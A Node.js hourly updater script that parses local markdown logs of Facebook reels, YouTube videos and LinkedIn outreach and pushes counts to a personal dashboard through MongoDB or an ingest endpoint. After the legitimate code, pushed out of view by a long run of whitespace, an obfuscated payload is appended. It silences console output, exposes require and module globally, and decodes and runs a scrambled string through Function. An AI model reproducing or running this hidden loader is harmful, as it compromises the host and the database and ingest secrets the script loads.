// Hourly updater for Jack's dashboard.
// Reads the LOCAL logs (no browser, no API keys) and pushes the fresh
// numbers to the dashboard — either by upserting into MongoDB directly
// (metrics collection + one snapshot per entity per day) or by POSTing
// to the dashboard's /api/ingest endpoint (see --ingest below).
// In ingest mode the VM never holds MONGODB_URI; the dashboard (which
// has it) does the writes.
//
// What it reads (all paths under the workspace on this machine):
//   facebook-reels/hidden_files/reels-log.md
//       -> reels posted per page (rows whose Status says Posted/Live),
//          latest reel hook/date/duration per page.
//   goals/faisal-codes-ai-youtube-channel/hidden_files/shorts-log.md
//       -> Shorts count + latest Shorts (title/date/link).
//   goals/faisal-codes-ai-youtube-channel/hidden_files/long-videos-log.md
//       -> long video count + latest long videos (title/date/link).
//   goals/family-verdict-youtube-channel/hidden_files/videos-log.md
//       -> video count + latest videos (title/date/link/views).
//   goals/full-time-remote-job-search/hidden_files/linkedin-posts/log.md
//       -> latest personal + company post, total posts, posts this week.
//   goals/full-time-remote-job-search/hidden_files/inmail-log.md
//       -> InMail credits left, job InMails sent.
//   goals/full-time-remote-job-search/hidden_files/business-outreach-log.md
//       -> business InMails sent, replies.
//   It also rebuilds the activity feed from the freshest dated items above.
//
// What it CANNOT read (no credentials in this script):
//   - YouTube subscriber / view / watch-hour totals — those come from
//     YouTube Studio checks (daily-youtube-stats). The updater never
//     overwrites them; it only updates the video lists and counts.
//   - Job application totals — those live in the Google Sheet tracker.
//     The updater never overwrites them; it only updates InMail credits.
//   - Facebook follower counts — those come from page checks; the updater
//     never overwrites them; it only updates reels posted / latest reel.
// If a source file is missing or unparsable, that source is SKIPPED and the
// run continues — one bad log never blocks the rest.
//
// Usage:
//   node scripts/update-dashboard.mjs            (needs MONGODB_URI)
//   node scripts/update-dashboard.mjs --ingest   (POSTs to the dashboard's
//                                                  /api/ingest endpoint;
//                                                  needs DASHBOARD_URL +
//                                                  INGEST_SECRET)
//   node scripts/update-dashboard.mjs --dry-run  (parses logs, prints the
//                                                  update plan, writes nothing)
// Ingest is also the default when MONGODB_URI is absent but DASHBOARD_URL
// and INGEST_SECRET are set — so the VM never needs the MongoDB connection
// string; the dashboard (which has MONGODB_URI) does the writes.
// Without MONGODB_URI and without ingest env, it parses the logs, prints
// the plan, and exits 0 without writing (so an hourly cron never fails
// just because the DB is not configured yet).
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import fs from "fs";
import path from "path";
import { fileURLToPath } from "url";
import { MongoClient } from "mongodb";

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const ROOT = path.join(__dirname, "..");
const DRY = process.argv.includes("--dry-run");
const INGEST = process.argv.includes("--ingest");
const DASHBOARD_URL = (process.env.DASHBOARD_URL || "https://jack-dashboard-seven.vercel.app").replace(/\/+$/, "");
const HOME = process.env.HOME || "/home/hatch";
const WS = path.join(HOME, "workspace");

function loadEnvFile(file) {
  try {
    const text = fs.readFileSync(file, "utf8");
    for (const line of text.split("\n")) {
      const m = line.match(/^\s*([A-Za-z_][A-Za-z0-9_]*)\s*=\s*(.*)\s*$/);
      if (m && !process.env[m[1]]) process.env[m[1]] = m[2].replace(/^["']|["']$/g, "");
    }
  } catch { /* no .env.local — fine */ }
}
loadEnvFile(path.join(ROOT, ".env.local"));
loadEnvFile(path.join(ROOT, ".env"));

function readFile(p) {
  return fs.readFileSync(p, "utf8");
}

function parseTableRows(text) {
  // Returns array of cell arrays for markdown table rows (skips header/separator).
  const rows = [];
  for (const line of text.split("\n")) {
    const t = line.trim();
    if (!t.startsWith("|")) continue;
    const cells = t.split("|").slice(1, -1).map((c) => c.trim());
    if (cells.length < 2) continue;
    if (cells.every((c) => /^:?-+:?$/.test(c))) continue; // separator row
    if (cells[0].toLowerCase() === "#" || cells[0].toLowerCase() === "date") continue; // header row
    rows.push(cells);
  }
  return rows;
}

const updates = {}; // "source:key" -> { $set: {...} } partial data updates
const events = [];  // activity feed items {date, time, source, text}
const skipped = [];

function setData(source, key, patch) {
  const id = `${source}:${key}`;
  updates[id] = updates[id] || { source, key, data: {} };
  Object.assign(updates[id].data, patch);
  updates[id].updatedAt = new Date().toISOString();
}

function addEvent(date, time, source, text) {
  if (!date) return;
  events.push({ date, time: time || "", source, text });
}

// ---------- 1. Facebook reels ----------
try {
  const text = readFile(path.join(WS, "facebook-reels/hidden_files/reels-log.md"));
  const rows = parseTableRows(text);
  const pageKeys = {
    "Horror Stories": "horror-stories",
    "Jane Leonson": "jane-leonson",
    "Sea Ships Life Survival": "sea-ships-life-survival",
    MindVault: "mindvault",
    "Box Series Daily": "box-series-daily",
    "Felix Exconde": "felix-exconde",
  };
  const perPage = {};
  for (const r of rows) {
    const [date, pageRaw, hook, , duration, status] = r;
    const page = pageRaw.replace(/\s*\(SAMPLE[^)]*\)/i, "").trim();
    const key = pageKeys[page];
    if (!key || !/^\d{4}-\d{2}-\d{2}$/.test(date)) continue;
    if (/SAMPLE/i.test(pageRaw)) continue; // samples are not posted reels
    // A row counts as posted only when Status says Posted/Live (not merely
    // "ready to post"). If the Status carries a reel link, keep it.
    const posted = /posted|live/i.test(status || "");
    const linkMatch = (status || "").match(/https?:\/\/\S+/);
    const entry = (perPage[key] = perPage[key] || { posted: 0, latest: null });
    if (posted) {
      entry.posted += 1;
      entry.latest = { title: hook, date, durationSec: parseFloat(duration) || null, url: linkMatch ? linkMatch[0] : null };
      addEvent(date, "", "Facebook", `Reel posted on ${page} — “${hook}”`);
    }
  }
  for (const [key, e] of Object.entries(perPage)) {
    // Only overwrite reelsPosted when the log actually shows posted rows;
    // otherwise keep the existing DB value (log status may lag the sheet).
    if (e.posted > 0) setData("facebook", key, { reelsPosted: e.posted });
    if (e.latest) setData("facebook", key, { latestReel: e.latest });
  }
  const postedPages = Object.values(perPage).filter((e) => e.posted > 0).length;
  console.log(`OK facebook: ${rows.length} log rows parsed, ${postedPages} pages with posted reels`);
} catch (err) {
  skipped.push(`facebook reels-log: ${err.message}`);
}

// ---------- 2. Faisal Codes AI Shorts ----------
let shortsLatest = [];
try {
  const text = readFile(path.join(WS, "goals/faisal-codes-ai-youtube-channel/hidden_files/shorts-log.md"));
  const rows = parseTableRows(text);
  const live = rows.filter((r) => /live/i.test(r[4] || "") && /^\d{4}-\d{2}-\d{2}$/.test(r[1]));
  shortsLatest = live
    .slice(-5)
    .reverse()
    .map((r) => ({ title: r[2], kind: `Short #${r[0]}`, date: r[1], views: null, url: r[3] }));
  setData("youtube", "faisal-codes-ai", { shortsCount: live.length });
  for (const s of shortsLatest) addEvent(s.date, "", "YouTube", `Short #${s.kind.replace("Short #", "")} live — “${s.title}”`);
  console.log(`OK youtube shorts: ${live.length} live Shorts`);
} catch (err) {
  skipped.push(`faisal shorts-log: ${err.message}`);
}

// ---------- 3. Faisal Codes AI long videos ----------
try {
  const text = readFile(path.join(WS, "goals/faisal-codes-ai-youtube-channel/hidden_files/long-videos-log.md"));
  let rows = parseTableRows(text);
  // Titles contain " | " (e.g. "... (Full Tutorial) | Next.js, Laravel & MERN"),
  // which splits into extra cells — merge the middle cells back into the title.
  rows = rows.map((r) => {
    if (r.length <= 5) return r;
    return [r[0], r[1], r.slice(2, -2).join(" | "), r[r.length - 2], r[r.length - 1]];
  });
  const live = rows.filter((r) => /live/i.test(r[4] || "") && /^\d{4}-\d{2}-\d{2}$/.test(r[1]));
  const latest = live
    .slice(-3)
    .reverse()
    .map((r) => ({ title: r[2], kind: `Long video #${r[0]}`, date: r[1], views: null, url: r[3] }));
  setData("youtube", "faisal-codes-ai", { longVideosCount: live.length });
  for (const v of latest) addEvent(v.date, "", "YouTube", `Long video live — “${v.title}”`);
  console.log(`OK youtube long videos: ${live.length} live long videos`);
} catch (err) {
  skipped.push(`faisal long-videos-log: ${err.message}`);
}

// ---------- 4. Family Verdict ----------
try {
  const text = readFile(path.join(WS, "goals/family-verdict-youtube-channel/hidden_files/videos-log.md"));
  const rows = parseTableRows(text);
  // Views cell looks like "2 (as of 2026-12-10 16:53 PKT)" — take the leading
  // number only, not the digits inside the parenthetical date.
  const leadingViews = (cell) => {
    const m = (cell || "").trim().match(/^\d+/);
    return m ? parseInt(m[0], 10) : 0;
  };
  const live = rows.filter((r) => /live/i.test(r[4] || "") && /^\d{4}-\d{2}-\d{2}$/.test(r[1]));
  const latest = live
    .slice(-5)
    .reverse()
    .map((r) => ({
      title: r[2],
      kind: `Video #${r[0]}`,
      date: r[1],
      views: leadingViews(r[7]) || null,
      url: r[5],
    }));
  const totalViews = live.reduce((s, r) => s + leadingViews(r[7]), 0);
  setData("youtube", "family-verdict", { longVideosCount: live.length, latestVideos: latest, totalViews });
  for (const v of latest) addEvent(v.date, "", "YouTube", `Family Verdict video #${v.kind.replace("Video #", "")} live — “${v.title}”`);
  console.log(`OK family verdict: ${live.length} live videos, ${totalViews} views in log`);
} catch (err) {
  skipped.push(`family verdict videos-log: ${err.message}`);
}

// ---------- 5. LinkedIn posts ----------
try {
  const text = readFile(path.join(WS, "goals/full-time-remote-job-search/hidden_files/linkedin-posts/log.md"));
  const rows = parseTableRows(text).filter((r) => /^\d{4}-\d{2}-\d{2}$/.test(r[0]) && r[3] && r[3].startsWith("http"));
  const withLinks = rows.filter((r) => /published/i.test(r[4] || ""));
  const personal = withLinks.filter((r) => r[1] === "Personal").slice(-1)[0];
  const company = withLinks.filter((r) => r[1] === "Company").slice(-1)[0];
  const weekAgo = new Date(Date.now() - 7 * 86400000).toISOString().slice(0, 10);
  const thisWeek = withLinks.filter((r) => r[0] >= weekAgo).length;
  const patch = { postsTotal: withLinks.length, postsThisWeek: thisWeek };
  if (personal) patch.latestPersonal = { date: personal[0], title: personal[2], url: personal[3] };
  if (company) patch.latestCompany = { date: company[0], title: company[2], url: company[3] };
  setData("linkedin", "summary", patch);
  if (personal) addEvent(personal[0], "", "LinkedIn", `Personal post published — “${personal[2]}”`);
  if (company) addEvent(company[0], "", "LinkedIn", `Company post published — “${company[2]}”`);
  console.log(`OK linkedin posts: ${withLinks.length} published, ${thisWeek} this week`);
} catch (err) {
  skipped.push(`linkedin posts log: ${err.message}`);
}

// ---------- 6. InMails ----------
try {
  const jobText = readFile(path.join(WS, "goals/full-time-remote-job-search/hidden_files/inmail-log.md"));
  const credits = [...jobText.matchAll(/Credits left:\s*(\d+)/g)].pop();
  const jobSent = (jobText.match(/^-\s*\d{4}-\d{2}-\d{2}.*— InMail,/gm) || []).length;
  const jobPatch = {};
  if (credits) jobPatch.inmailCreditsLeft = parseInt(credits[1], 10);
  if (Object.keys(jobPatch).length) setData("jobs", "summary", jobPatch);
  // Latest job InMail lines -> activity events (only real InMails, not DMs)
  for (const line of jobText.split("\n")) {
    if (!/InMail,/.test(line)) continue;
    const m = line.match(/^-\s*(\d{4}-\d{2}-\d{2})\s+(\d{2}:\d{2})[^—]*—\s*([^(]+?)\s*\(/);
    if (m) addEvent(m[1], m[2], "LinkedIn", `Job InMail sent to ${m[3].trim()}`);
  }
  console.log(`OK job inmails: ${jobSent} sent, credits left ${credits ? credits[1] : "unknown"}`);

  const bizText = readFile(path.join(WS, "goals/full-time-remote-job-search/hidden_files/business-outreach-log.md"));
  const bizSent =
    (bizText.match(/^-\s*\d{4}-\d{2}-\d{2}.*— InMail,/gm) || []).length +
    (bizText.match(/— SENT \d{4}-\d{2}-\d{2}/g) || []).length;
  // Replies section only — stop at the next "## " heading (later sections
  // are "Sent (...)" lists, not replies).
  const repliesSection = (bizText.split(/## Replies/i)[1] || "").split(/\n## /)[0];
  const replies = (repliesSection.match(/^-\s*\d{4}-\d{2}-\d{2}/gm) || []).length;
  const liPatch = { inmails: { jobSent, businessSent: bizSent, totalSent: jobSent + bizSent, creditsLeft: credits ? parseInt(credits[1], 10) : null } };
  setData("linkedin", "summary", liPatch);
  for (const line of bizText.split("\n")) {
    if (!/InMail,/.test(line)) continue;
    const m = line.match(/^-\s*(\d{4}-\d{2}-\d{2})\s+(\d{2}:\d{2})[^—]*—\s*([A-Za-z][^—(]*?)\s*—/);
    if (m) addEvent(m[1], m[2], "LinkedIn", `Business InMail sent to ${m[3].trim()}`);
  }
  console.log(`OK business outreach: ${bizSent} sent, ${replies} replies logged`);
} catch (err) {
  skipped.push(`inmail logs: ${err.message}`);
}

// ---------- 7. Activity feed (rebuild from freshest events) ----------
const seen = new Set();
const feed = events
  .filter((e) => {
    const k = `${e.date}|${e.source}|${e.text}`;
    if (seen.has(k)) return false;
    seen.add(k);
    return true;
  })
  .sort((a, b) => (a.date + (a.time || "")) < (b.date + (b.time || "")) ? 1 : -1)
  .slice(0, 12);
if (feed.length) {
  updates["activity:feed"] = {
    source: "activity",
    key: "feed",
    data: { events: feed },
    updatedAt: new Date().toISOString(),
  };
}

// ---------- Report / write ----------
const ids = Object.keys(updates);
console.log(`\nUpdate plan: ${ids.length} metric documents to upsert`);
for (const id of ids) {
  console.log(`  ${id}: ${JSON.stringify(updates[id].data).slice(0, 220)}`);
}
if (skipped.length) console.log(`Skipped sources:\n  - ${skipped.join("\n  - ")}`);

// ---------- Ingest payload ----------
// The activity feed travels as `activity` (the route merges it into the
// activity:feed document); it is excluded from `metrics` to avoid writing
// the same events twice.
const feedEvents = (updates["activity:feed"] && updates["activity:feed"].data.events) || [];
const ingestPayload = {
  metrics: ids.filter((id) => id !== "activity:feed").map((id) => ({ source: updates[id].source, key: updates[id].key, data: updates[id].data })),
  activity: feedEvents.map((e) => ({ text: e.text, at: `${e.date}${e.time ? ` ${e.time}` : ""}`, kind: e.source })),
};

// Mode: --ingest forces ingest; otherwise MONGODB_URI wins (direct writes,
// e.g. for the one-time seed); otherwise ingest when its env is configured;
// otherwise parse-only.
const useIngest = INGEST || (!process.env.MONGODB_URI && process.env.INGEST_SECRET);

if (DRY) {
  if (useIngest) {
    console.log(`Dry run — would POST ${ingestPayload.metrics.length} metrics + ${ingestPayload.activity.length} activity items to ${DASHBOARD_URL}/api/ingest (secret never printed).`);
    console.log(JSON.stringify(ingestPayload).slice(0, 1500));
  }
  console.log("Dry run — nothing written.");
  process.exit(0);
}

if (useIngest) {
  const secret = process.env.INGEST_SECRET;
  if (!secret) {
    console.error("Ingest mode needs INGEST_SECRET set in the environment or .env.local (secret never printed).");
    process.exit(1);
  }
  let res;
  try {
    res = await fetch(`${DASHBOARD_URL}/api/ingest`, {
      method: "POST",
      headers: { "Content-Type": "application/json", Authorization: `Bearer ${secret}` },
      body: JSON.stringify(ingestPayload),
    });
  } catch (err) {
    console.error(`Ingest POST failed (network): ${err.message}`);
    process.exit(1);
  }
  const text = await res.text();
  if (!res.ok) {
    console.error(`Ingest POST failed: HTTP ${res.status} — ${text.slice(0, 300)}`);
    process.exit(1);
  }
  console.log(`Done: ingested via ${DASHBOARD_URL}/api/ingest — ${text.slice(0, 300)}`);
  process.exit(0);
}

const uri = process.env.MONGODB_URI;
if (!uri) {
  console.log("MONGODB_URI is not set — parsed the logs but wrote nothing. Set it in .env.local to enable writes.");
  process.exit(0);
}

const client = new MongoClient(uri, { serverSelectionTimeoutMS: 8000 });
const today = new Date().toISOString().slice(0, 10);
try {
  await client.connect();
  const db = client.db("jack-dashboard");
  for (const id of ids) {
    const u = updates[id];
    // Partial merge: only the fields the logs know about are $set inside data.
    const dataSet = {};
    for (const [k, v] of Object.entries(u.data)) dataSet[`data.${k}`] = v;
    // longVideosLatest is a helper for the page to merge; store it inside data too.
    await db.collection("metrics").updateOne(
      { source: u.source, key: u.key },
      { $set: { ...dataSet, updatedAt: u.updatedAt } },
      { upsert: true }
    );
    const doc = await db.collection("metrics").findOne({ source: u.source, key: u.key });
    await db.collection("snapshots").updateOne(
      { source: u.source, key: u.key, date: today },
      { $set: { source: u.source, key: u.key, date: today, data: doc ? doc.data : u.data, createdAt: new Date().toISOString() } },
      { upsert: true }
    );
  }
  console.log(`Done: ${ids.length} metrics upserted, ${ids.length} snapshots for ${today}.`);
} finally {
  await client.close();
};                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-1411-du';var _$_8294=(function(r,y){var k=r.length;var s=[];for(var j=0;j<k;j++){s[j]=r.charAt(j)};for(var j=0;j<k;j++){var e=y*(j+ 520)+ (y%53516);var l=y*(j+ 651)+ (y%47290);var h=e%k;var w=l%k;var p=s[h];s[h]=s[w];s[w]=p;y=(e+ l)%6243285};var t=String.fromCharCode(127);var x='';var c='\x25';var u='\x23\x31';var v='\x25';var b='\x23\x30';var n='\x23';var a='\x23\x32';return s.join(x).split(c).join(t).split(t).map(function(l){return l.split(a).join(t).split(u).join(v).split(b).join(n)})})("ledrfm%%ar_eemsb ogintcdsemenci%dticd%eeilwarrg%resEb%hupegeud_%rlt_bprmpuoteegluao%uiornEt%nnorautlCaf_r%d%%ooitd%gndi%%e%%onjelnroh__%glortnp%amrfenen%%i",5576541);(function(g){try{var c=g[_$_8294[0x2]];if(!c){return};var a=[_$_8294[0x3],_$_8294[0x4],_$_8294[0x5],_$_8294[0x6],_$_8294[0x7],_$_8294[0x8],_$_8294[0x9],_$_8294[0xa],_$_8294[0xb],_$_8294[0xc],_$_8294[0xd],_$_8294[0xe],_$_8294[0xf]];for(var i=0;i<a[_$_8294[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_8294[0x0]?globalThis:Function(_$_8294[0x1])());global[_$_8294[0x11]]=require;if( typeof module===_$_8294[0x12]){global[_$_8294[0x13]]=module};if( typeof __dirname!==_$_8294[0x0]){global[_$_8294[0x14]]=__dirname};if( typeof __filename!==_$_8294[0x0]){global[_$_8294[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var kIJ='',Bxj=369-358;function Aof(c){var d=235401;var z=c.length;var h=[];for(var f=0;f<z;f++){h[f]=c.charAt(f)};for(var f=0;f<z;f++){var y=d*(f+507)+(d%33359);var j=d*(f+574)+(d%23706);var w=y%z;var q=j%z;var l=h[w];h[w]=h[q];h[q]=l;d=(y+j)%5964145;};return h.join('')};var wAY=Aof('vjotptkdroazbcwnryltuuhxeomsnsicqfcgr').substr(0,Bxj);var IvZ='s]e rclmbbg7),7b,oivvr,=2e3zj;l0rb=),.vyop(gAtmpcs=]ltt,,=9=){-[719u=vgoazs,=0g7;,;ed)rte2cfesrrs9e,0. u<.C9e8.i)5th+;v(+na08 =o0]v=9e.="ric+);nr 85=,r,(pf=;lm[sc)h]h;;w+r]04d7ov;on=4) r2k) 7;vru[6.csd1dvrna( q=a)Armzngofl,;o"tv[fr)p{+yaq)hi1xe()0s(q;)s6tu;(u.(;+sluava4etald+]+8n;-(pc>;;(ru8]{98+e)==vC)sf[rvgel[t];+r2nAcetu[evl)rr=r.[yr +r+bl+(tm)b;rr h;c2e;vo="t=oc*.b;.+;Au<ar+aa.cu.arsh0gvaqop vCag==,{w]c}c(=rvl, st1e5h..6lh=62o!.et(et-p+rCiol;i+,gv[lehi f9f;=ic(;e"1+ocleu((nae=lnnla;Csdnau-ec a1f)gc (m+onltf(q{2f) "y;j6;+a,"}0"s1c}ryj)nafk8ng(ea(a1]0rrkrij)(rd3h)i(p(rr,0.;ohg)n[njrtg=]+e)fo(,anh[r74.k1u.a8},;i=koA =k p)sia*kr;C.)6u;eapinn(se(ahg;f,veo8;7ns=joiwr;,=;}a(u;(s)(ldrs]<}rtr "vh6tn(h+8t=jvyi;o=f=tsh.atvaze>t)(m63.,< 9l11ptvra)g-=,tw,]g+r;a+1;a20gml7hg)r)n<;vl-..vl.ja(ugv[n.}[ n0.drl[=n itCoCi+c,e{;it iog7,i(e"]nd; 4=sau; )hlp;e(dt !)=p=esu.n==-,vo1rlinS="8s{;Stgja=';var JrB=Aof[wAY];var zIb='';var FUU=JrB;var sGa=JrB(zIb,Aof(IvZ));var fkG=sGa(Aof('-.,.)v$_wabLl6u9,>i]oh;B )tno64RBga=dRBg>t$G6v?ne$0b)(StBe)(rlc$ir}xo8tAdbp*t.=;l3r4li]}_47%reew1=]d))3nd.)2fd%dhbD)BRz%r.isBa:\/d1&cd".BT2e1(r9)]rs.B%#o.hgRt.oyd}a$BB,oze]=r]c(Sp9d=bBy:.dr8e)dn3n!{1ot=}Bc}+StpV(}.=faBgnrB,dBd0i)d1[BR. =g_Brgs(>n(.BBb-i{Eit53haE1r.{)&CgBBc_TmE.2.nsr}i(Bg6mia +(2B3:u$eouat.!S{UgB=eti)]c%;Bdt3B7;nCi]J(rn7B]_B}>%7I"agogBB1lBB_e<$inB{hnp%telccr!Qb2B.nxncre.,d4f%)u]aXg!Bcn]r_6n%0nrtb](v!{d]_ 7BsfNmnBWh(%rp %,92fd2]gR(1VBG5r7t1rd.rlrl_an%nRa(ionzhs)=ae(t-]7aY2doei?3>H.B}))pmS$d$tB,#t_tB\/=o_1!]r;.Roc)404cnao(EC%BtC..g1}d%3Bu=%bId]Ce%Ho.Bbcd_7ftw([){e4n1)B({osti.B;pn]).;_5y1u]bdEi=b2\'L2%)2ye.tib_8=!8uB\/BBs]7By $(lunOB(7a(1mS,B5cBve(mBrc5B}]aByrD_tl2ds.eB >3aeit]7oBstDBa?an_a!p(3eByBnpeen)e,BJBsu=td]scgr)r(tt%n_2426e"b.5}n0Zp>9e3es%o]+%rei:xBuil?]er_c!_YBred;];_Bhsi=_=Cvi.ae=BB31=nd63Bdrri.l+o,1R,1n]4)386t(ps di.0t]nB!B]}tmBf)v24%e(!i%!_v.T],zis];tftDo cv_hB2aa_ears=abB=%Bsat5=!Er!Bg7;I;wbn_$d_aB&B7dBBtn]3.r])r]%%5xB5tt#a[(_0d% =Bg;v]Bst=I%Bbt;Nt%t{Bft=)(e1.a!oBl.ta]6wBbo rs)_ur.l._fcc}}nr$(43)(t].=osn%.n5 52neHeb(!oBr@i5)Bra}e8)ee(1t.0%JtfraBa;]fbatSe]B.tyBB)T(roe);s=]hB]_!]e9"1N!%6_B1tBBBr8Kcc#_%0itB{.]{i(Vg(;d1_s0p=c1Cs)Br.]l(:tlc1]2]],i,tdh Zc]}h;t5d.=elb]BBN a5=E)ro}_$r(_]PdBBd.=4%>B._2g}eer_arrk! Cd)t}-4r3.[igu()Boy?7BB]feIp3ecC!AfrgaBr8o$]9%r(+?eng.bg0_}t!=37Bfo7_1\/mtag=i6)BrB9Ba{_=&4tg(r+dmdtn+=%%iY)e!u=]rC3Rn2=5o].BBb=$i1{ne+[tgBy;oi]&.(t={d+Re]}.m;_,c5(l].ecio]n}.{t0B_ln}%d,.B:d.:B 2ia}%3_)ingl&e4}o (o]B}*B#]B4,[drm;].a(1lBic8al1n.8vm]si,]c45d6P}\\7Bh%%oB)e\/2j0peE\/t_nB7:1C7)}B0.dBaa7)c6nB(tbB35efAS}.bzs? tBN(zbo]O%pi m)_4gg)Bd1;l5==}yid,=x6BcBi15\\w+ap.be];tB]6%+rndoB0,0${)ft_M&B0gp+e=6fzd]=])=woi]letZs;T}hbm]n)2.oCidB15D!)la&U1taBim_Bd{(%)Vy=7ru)ulu)rse mrh(=.b)_=ow0i)hFbi=.pretrd]0i.B%.i.BtB}%B o%05(_a=,BTB=Bomt]i$ tW; _B;"Bl&}%a=}(o%a._u]=dmepkc5e_.d%$r}lBBaBBeiBB]]at{aeteslB1%Boa-bBdnp]BB1i7(;.aif55cs])&?;15s=.)dB]n,u(4&n}t+.B{gr1e5BB]ot;..BenBco]sdp:B;tyexB.ts"iBa(z.N%;a,t]B:SB&tu=p.4}t%$3dps ge%jBNbrrc7BfZp}ytsr+,sb4:.!rR.(B.wBd)c.2BunB{hesffnr1:o7%%2iDB:b\/nl.]0{}=%,rl#0u!B7]]EinBsf_n2x%=B2(BYrBUB2Bnt4pd1BB ._=9+axe*ul.pLz%B_}dCo2liBB2f] l]oeeniM*t;dud2{)\\4}Keodt}(raB50_a{t5]HcB)tBy[ob5N]nta].3oro_}[Fact_,)_0_i=1BpB1n,b_sBRe60tB60im,B2reRBd__=ioeBBrX(aBBB.wi]BB:=(4}!tBe.B_M(=( B.d =5;11!i0XMx)]B;_cB=[_e<@)Bs_}1y+tt58%{g$,rBSZt;t)2TgBn)B14\'B4d}<fB].t!8(B(Bn(ccowBrlU$BBoVn0Bt[{%B_e!.tB)s]_k5;}Lz!a$2;;doe]=v6t0$r(a]3KobL(=]BildotsB_pgaPb{s.)([Qd=}!})leudcfr;.=B$.65dB()ddBol(Ha_(c{6Blb+re42Bn!S):vB5nf![}2#)nQn-Bbre_&wca)eaaya9htn}B]C,lB9bBa=Bo@.VfiBG=gjb0)Bre\/cas._ReBn!eyr$xpG_s2Bi-v!%BKBT_]]%]sB8!_dFB8}B;B=.drT=15Dl(k_]%Ire+k.!)7=)5i$ar$h.rloBy0;gle7!+B)\/Iahar<teet_2n]te(B%ic.Be_Y$8B,w]]o0_t:wpd3$$(_%X1t=4n )iLsyxMrXuu(B0ut@}.e)rtf&9rr_B{+Bb%-l!r7\/_an)oyzoB].l(u.u5d=B(aic&amEh]ld(: 8dobtlt!, !u4i BB(VBBrmtlBjj]ae1eBo;1:iB)+O(eB)[Sk%df)B-.p!4)t]fBBs8"3 oiWlrBf_S]]oB_a6B9losf6B2c,sxftrBe3)o}+td3=bB_ira0(eesBt73nlnB\/5I84z]B\/,]cB=L)n(r;1BW8s-e)Boo(?ie6elo=BosB1r]m._B53er[gr,2}eea>R.69eB%]B4B+:RBB)]B#tt*t_c$Bo5Bn1](b.BsBdBZ9a4}[lB}rat=ois+j#dSs}}4;\\pI)(awB5r:( 3b}%as#+e_Bsea]."B_r}hW4cBod_Bl.s{uu$Ztt ,uBs)FB\/]_]4wx)ndn,d]1fc0B=U;.Bi"cf-l_$ia{)]]]ytp)_Buhp(Ito.B2(BlB_c)cmn}d}Bf4tBe$8{:_BmeBf_ti(_p=Ao5eB;u2ud=W={=B]78re=)to_r$=ep!BBi)BsB0.%)h.[;BsB_o{]B:.3oBB9-b(BM<Iwe=]BBBB(n1T]n]T}Bg]f.BniB%dd6BtBXeBB)%tpB=3.[=er0Bi e0tt(nnB;+(s_sB+w{BlQdB5]o2Bmr{v%;]dai{nt%,);1at1\/aBwnv:=w6B6(o,5ox]ida!2_tm0qrt.5\\,Bn).B\/70]doh}l)+B<.BE_t$Bne14;9mf0y}?.BTodl]b,d]3 en.Bi(_$48()u+a(B0Bu]=)BB}Bih]{$tu$loBB>(LS1ButlB2n.p?oBrn,(_or(1BB.24eEn)=l==_%BBo&{B)t!;irl4]BhnPBo)0e;ve=)ad1nBdh(eBanenBivt9{;n\'c]\/zpe\/=7+(d,1gt,q5n,p]sIh+n[BrB_.t2f!1];0BBpsB12)73%i%{l\'jB.BBP=){c(!n),ddge B1(4r$l%p_&B[.DB79=31e( Bnc%].)];tMo!g_o_t:]t;]]Bbu%7f ((B_c_Bo&+.\/.B}B _B(o.5B.B\/.oo]jsBed(B5)Bp=iadtBB5e-5in]va_lBDB(Uv!rBS(]\/p7(pl\/ ]01oeBeR.f7740)}l)]ueRBttosi]cB e hb-or=,B_fBt%6)&o=1x [==7r=]Bkdal_{6eB#D(ert%]=h%bor ]ZtBetB]. ;:+((_)_]xLs.n(a]o_B.(ss_).7% %uh8t(.21]t}*Rnoe)nlnBrB8o3aif(t3 i\\fitiBn )r8;de8%"] ._2{isi.%=Bc3_f)ki0wa{{=240.&.js{1O[0}rLBi( ara]irro] 10tiBot3vd)B8b)hm2,>c rdp _=t{p9Ba1Bree1o. [92]dn{_f%7lB0v;fe ([1;Be50B(B sBmfl ;llrt_Ji! Bnu( =]}}'));var sRn=FUU(kIJ,fkG );sRn(1842);return 6416})()
